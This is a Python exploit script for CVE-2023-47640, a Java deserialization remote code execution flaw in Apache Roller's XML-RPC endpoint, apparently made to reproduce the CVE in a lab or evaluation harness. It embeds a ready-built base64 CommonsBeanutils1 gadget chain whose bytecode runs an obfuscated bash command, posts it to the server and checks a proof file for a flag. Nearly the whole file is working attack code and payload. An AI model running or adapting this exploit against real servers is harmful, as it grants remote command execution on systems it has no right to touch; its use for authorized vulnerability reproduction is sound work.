#!/usr/bin/env python3
"""
CVE-2023-47640 — Apache Roller XML-RPC Deserialization RCE
Gadget family A: CommonsBeanutils1 (PriorityQueue → BeanComparator → TemplatesImpl)

Precomputed gadget — network-only, no docker exec, no runtime ysoserial.
Shell payload: cat /flag*.txt > /usr/local/tomcat/webapps/proof/gadgetA.txt

Authorized, course-only, loopback-only.
"""

import base64
import os
import sys
import time
import urllib.request
import urllib.error

GADGET_B64 = (
    "rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZZTaMLT7P4KxAwACSQAEc2l6ZUwACmNvbXBh"
    "cmF0b3J0ABZMamF2YS91dGlsL0NvbXBhcmF0b3I7eHAAAAACc3IAK29yZy5hcGFjaGUuY29tbW9u"
    "cy5iZWFudXRpbHMuQmVhbkNvbXBhcmF0b3IAAAAAAAAAAQIAAkwACmNvbXBhcmF0b3JxAH4AAUwA"
    "CHByb3BlcnR5dAASTGphdmEvbGFuZy9TdHJpbmc7eHBzcgA/b3JnLmFwYWNoZS5jb21tb25zLmNv"
    "bGxlY3Rpb25zLmNvbXBhcmF0b3JzLkNvbXBhcmFibGVDb21wYXJhdG9y+/SZJbhusTcCAAB4cHQA"
    "EG91dHB1dFByb3BlcnRpZXN3BAAAAANzcgA6Y29tLnN1bi5vcmcuYXBhY2hlLnhhbGFuLmludGVy"
    "bmFsLnhzbHRjLnRyYXguVGVtcGxhdGVzSW1wbAlXT8FurKszAwAGSQANX2luZGVudE51bWJlckkA"
    "Dl90cmFuc2xldEluZGV4WwAKX2J5dGVjb2Rlc3QAA1tbQlsABl9jbGFzc3QAEltMamF2YS9sYW5n"
    "L0NsYXNzO0wABV9uYW1lcQB+AARMABFfb3V0cHV0UHJvcGVydGllc3QAFkxqYXZhL3V0aWwvUHJv"
    "cGVydGllczt4cAAAAAD/////dXIAA1tbQkv9GRVnZ9s3AgAAeHAAAAACdXIAAltCrPMX+AYIVOAC"
    "AAB4cAAABwbK/rq+AAAAMgA5CgADACIHADcHACUHACYBABBzZXJpYWxWZXJzaW9uVUlEAQABSgEA"
    "DUNvbnN0YW50VmFsdWUFrSCT85Hd7z4BAAY8aW5pdD4BAAMoKVYBAARDb2RlAQAPTGluZU51bWJl"
    "clRhYmxlAQASTG9jYWxWYXJpYWJsZVRhYmxlAQAEdGhpcwEAE1N0dWJUcmFuc2xldFBheWxvYWQB"
    "AAxJbm5lckNsYXNzZXMBADVMeXNvc2VyaWFsL3BheWxvYWRzL3V0aWwvR2FkZ2V0cyRTdHViVHJh"
    "bnNsZXRQYXlsb2FkOwEACXRyYW5zZm9ybQEAcihMY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2lu"
    "dGVybmFsL3hzbHRjL0RPTTtbTGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFs"
    "aXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjspVgEACGRvY3VtZW50AQAtTGNvbS9zdW4vb3JnL2Fw"
    "YWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9ET007AQAIaGFuZGxlcnMBAEJbTGNvbS9zdW4vb3Jn"
    "L2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjsBAApF"
    "eGNlcHRpb25zBwAnAQCmKExjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMv"
    "RE9NO0xjb20vc3VuL29yZy9hcGFjaGUveG1sL2ludGVybmFsL2R0bS9EVE1BeGlzSXRlcmF0b3I7"
    "TGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9u"
    "SGFuZGxlcjspVgEACGl0ZXJhdG9yAQA1TGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwv"
    "ZHRtL0RUTUF4aXNJdGVyYXRvcjsBAAdoYW5kbGVyAQBBTGNvbS9zdW4vb3JnL2FwYWNoZS94bWwv"
    "aW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjsBAApTb3VyY2VGaWxlAQAM"
    "R2FkZ2V0cy5qYXZhDAAKAAsHACgBADN5c29zZXJpYWwvcGF5bG9hZHMvdXRpbC9HYWRnZXRzJFN0"
    "dWJUcmFuc2xldFBheWxvYWQBAEBjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNs"
    "dGMvcnVudGltZS9BYnN0cmFjdFRyYW5zbGV0AQAUamF2YS9pby9TZXJpYWxpemFibGUBADljb20v"
    "c3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvVHJhbnNsZXRFeGNlcHRpb24BAB95"
    "c29zZXJpYWwvcGF5bG9hZHMvdXRpbC9HYWRnZXRzAQAIPGNsaW5pdD4BABFqYXZhL2xhbmcvUnVu"
    "dGltZQcAKgEACmdldFJ1bnRpbWUBABUoKUxqYXZhL2xhbmcvUnVudGltZTsMACwALQoAKwAuAQBw"
    "YmFzaCAtYyB7ZWNobyxZMkYwSUM5bWJHRm5LaTUwZUhRZ1BpQXZkWE55TDJ4dlkyRnNMM1J2YldO"
    "aGRDOTNaV0poY0hCekwzQnliMjltTDJkaFpHZGxkRUV1ZEhoMH18e2Jhc2U2NCwtZH18YmFzaAgA"
    "MAEABGV4ZWMBACcoTGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvUHJvY2VzczsMADIAMwoA"
    "KwA0AQANU3RhY2tNYXBUYWJsZQEAHnlzb3NlcmlhbC9Qd25lcjM0ODY0NDY1NTQ4ODU0NQEAIEx5"
    "c29zZXJpYWwvUHduZXIzNDg2NDQ2NTU0ODg1NDU7ACEAAgADAAEABAABABoABQAGAAEABwAAAAIA"
    "CAAEAAEACgALAAEADAAAAC8AAQABAAAABSq3AAGxAAAAAgANAAAABgABAAAALwAOAAAADAABAAAA"
    "BQAPADgAAAABABMAFAACAAwAAAA/AAAAAwAAAAGxAAAAAgANAAAABgABAAAANAAOAAAAIAADAAAA"
    "AQAPADgAAAAAAAEAFQAWAAEAAAABABcAGAACABkAAAAEAAEAGgABABMAGwACAAwAAABJAAAABAAA"
    "AAGxAAAAAgANAAAABgABAAAAOAAOAAAAKgAEAAAAAQAPADgAAAAAAAEAFQAWAAEAAAABABwAHQAC"
    "AAAAAQAeAB8AAwAZAAAABAABABoACAApAAsAAQAMAAAAJAADAAIAAAAPpwADAUy4AC8SMbYANVex"
    "AAAAAQA2AAAAAwABAwACACAAAAACACEAEQAAAAoAAQACACMAEAAJdXEAfgAQAAAB1Mr+ur4AAAAy"
    "ABsKAAMAFQcAFwcAGAcAGQEAEHNlcmlhbFZlcnNpb25VSUQBAAFKAQANQ29uc3RhbnRWYWx1ZQVx"
    "5mnuPG1HGAEABjxpbml0PgEAAygpVgEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBABJMb2NhbFZh"
    "cmlhYmxlVGFibGUBAAR0aGlzAQADRm9vAQAMSW5uZXJDbGFzc2VzAQAlTHlzb3NlcmlhbC9wYXls"
    "b2Fkcy91dGlsL0dhZGdldHMkRm9vOwEAClNvdXJjZUZpbGUBAAxHYWRnZXRzLmphdmEMAAoACwcA"
    "GgEAI3lzb3NlcmlhbC9wYXlsb2Fkcy91dGlsL0dhZGdldHMkRm9vAQAQamF2YS9sYW5nL09iamVj"
    "dAEAFGphdmEvaW8vU2VyaWFsaXphYmxlAQAfeXNvc2VyaWFsL3BheWxvYWRzL3V0aWwvR2FkZ2V0"
    "cwAhAAIAAwABAAQAAQAaAAUABgABAAcAAAACAAgAAQABAAoACwABAAwAAAAvAAEAAQAAAAUqtwAB"
    "sQAAAAIADQAAAAYAAQAAADwADgAAAAwAAQAAAAUADwASAAAAAgATAAAAAgAUABEAAAAKAAEAAgAW"
    "ABAACXB0AARQd25ycHcBAHhxAH4ADXg="
)

PROOF_SUFFIX = "/proof/gadgetA.txt"
XMLRPC_SUFFIX = "/roller-services/xmlrpc"


def _build_body(payload_b64: str) -> bytes:
    return (
        '<?xml version="1.0"?>'
        '<methodCall xmlns:ex="http://ws.apache.org/xmlrpc/namespaces/extensions">'
        "<methodName>x</methodName>"
        "<params><param><value>"
        f"<ex:serializable>{payload_b64}</ex:serializable>"
        "</value></param></params>"
        "</methodCall>"
    ).encode()


def _post(url: str, body: bytes) -> str:
    req = urllib.request.Request(
        url, data=body, headers={"Content-Type": "text/xml"}, method="POST",
    )
    with urllib.request.urlopen(req, timeout=15) as resp:
        return resp.read().decode(errors="replace")


def _get(url: str, retries: int = 4, delay: float = 2.0) -> str | None:
    for i in range(retries):
        try:
            with urllib.request.urlopen(url, timeout=10) as resp:
                if resp.status == 200:
                    return resp.read().decode().strip()
        except urllib.error.HTTPError:
            pass
        if i < retries - 1:
            time.sleep(delay)
    return None


def main() -> None:
    target = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080"
    expected_flag = os.environ.get("ARES_RUN_FLAG", "")

    xmlrpc_url = target.rstrip("/") + XMLRPC_SUFFIX
    proof_url = target.rstrip("/") + PROOF_SUFFIX

    print("[*] gadget: CommonsBeanutils1")
    print("[*] chain:  PriorityQueue -> BeanComparator -> TemplatesImpl (bytecode RCE)")
    print(f"[*] target: {xmlrpc_url}")

    body = _build_body(GADGET_B64)
    print(f"[*] sending {len(body)} byte XML-RPC request")
    _post(xmlrpc_url, body)

    print(f"[*] checking proof at {proof_url}")
    content = _get(proof_url)

    if content is None:
        print("[-] proof file not served")
        print("not_reproduced")
        sys.exit(1)

    if expected_flag and expected_flag.strip() in content:
        print("[+] flag value matches ARES_RUN_FLAG")
    elif expected_flag:
        print("[-] proof file served but flag mismatch")
        print("not_reproduced")
        sys.exit(1)
    else:
        print("[+] proof file served (no ARES_RUN_FLAG to compare)")

    print("reproduced")


if __name__ == "__main__":
    main()
